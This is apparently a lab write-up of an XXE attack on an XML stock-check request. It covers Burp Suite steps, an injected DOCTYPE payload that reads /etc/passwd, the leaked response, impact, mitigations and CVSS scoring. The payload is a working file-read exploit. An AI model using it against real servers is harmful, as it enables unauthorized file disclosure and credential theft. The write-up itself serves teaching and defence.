# Title: Exploiting XXE Using External Entities to Retrieve Files

# **Description**

The application's stock-check feature accepts an XML request body and parses it using an XML parser with external entity processing enabled. The XML specification allows a `DOCTYPE` declaration to define **external entities** — references to resources outside the document, including local files (`file://`) and remote URLs (`http://`).

When the parser processes the entity reference `&xxe;`, it resolves the declared `SYSTEM` identifier, fetches the contents of the target file (e.g., `/etc/passwd`), and substitutes the file's contents directly into the XML document at the point of reference. If that substituted value is then reflected in the application's HTTP response, the attacker reads arbitrary files from the server's filesystem.

The vulnerable XML processing chain:

```
Client XML  →  DOCTYPE declares &xxe; = file:///etc/passwd
             →  Parser resolves &xxe; → reads /etc/passwd
             →  &xxe; value substituted into <productId>
             →  Application reflects <productId> contents in response
             →  /etc/passwd contents returned to attacker
```

# **Steps to Exploit**

1. Click **Check stock** on any product page and intercept the POST request in Burp Suite. Confirm the request body is XML.
2. Send the request to Repeater.
3. Insert the following `DOCTYPE` declaration immediately before the root `<stockCheck>` element, and replace the `<productId>` value with the entity reference `&xxe;`:

```xml
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck>
  <productId>&xxe;</productId>
  <storeId>1</storeId>
</stockCheck>
```

4. Send the modified request. The parser resolves `&xxe;` to the contents of `/etc/passwd` and reflects them in the error or response body.

# **Proof of Concept**

**Original request body:**

```xml
<stockCheck>
  <productId>1</productId>
  <storeId>1</storeId>
</stockCheck>
```

**Injected request body:**

```xml
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck>
  <productId>&xxe;</productId>
  <storeId>1</storeId>
</stockCheck>
```

**Expected response (excerpt):**

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
peter:x:1000:1000::/home/peter:/bin/bash
```

**Screenshot 1 – XML request body in Burp Repeater with injected DOCTYPE and entity reference:**

![XXE request with DOCTYPE injection](<images/Exploiting XXE using external entities to retrieve files.png>)

**Screenshot 2 – HTTP response leaking the contents of `/etc/passwd`:**

![Response showing /etc/passwd contents](<images/Exploiting XXE using external entities to retrieve files-1.png>)

# **Impact**

- Arbitrary file read from the server's filesystem in the context of the web server process.
- Disclosure of `/etc/passwd`, application configuration files, private keys, and source code.
- Enumeration of user accounts and system configuration.
- Can be chained: reading SSH private keys or application credentials enables lateral movement.
- If the parser supports nested entities, denial-of-service via Billion Laughs attack is also possible.

# **Mitigation / Remediation**

1. Disable external entity processing in the XML parser. In Java: `factory.setFeature("http://xml.org/sax/features/external-general-entities", false)`. In PHP: `libxml_disable_entity_loader(true)`. Consult your parser's documentation for the equivalent setting.
2. Disable `DOCTYPE` declarations entirely if they are not required for the application's functionality.
3. Use a data format that does not support entity declarations — consider migrating to JSON for stock check requests, which eliminates the XXE attack surface entirely.
4. Keep XML parser libraries updated to versions that have external entity processing disabled by default.
5. Apply network egress restrictions so the web server cannot make outbound connections, limiting SSRF impact from the same vector.

# **CVSS Score**

CVSS v3.1 Score: **7.5 (High)**
Vector: `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`

# **CVSS Justification**

| Metric | Value | Reasoning |
|---|---|---|
| Attack Vector | Network | Exploitable remotely by modifying the XML body of the stock check POST |
| Attack Complexity | Low | No special preconditions; payload is a standard XXE pattern |
| Privileges Required | None | Stock check is available to all unauthenticated visitors |
| User Interaction | None | Entirely attacker-driven |
| Scope | Unchanged | Impact confined to the application server's own filesystem |
| Confidentiality | High | Arbitrary file read exposes credentials, keys, and system data |
| Integrity | None | No write operations performed |
| Availability | None | No service disruption observed |
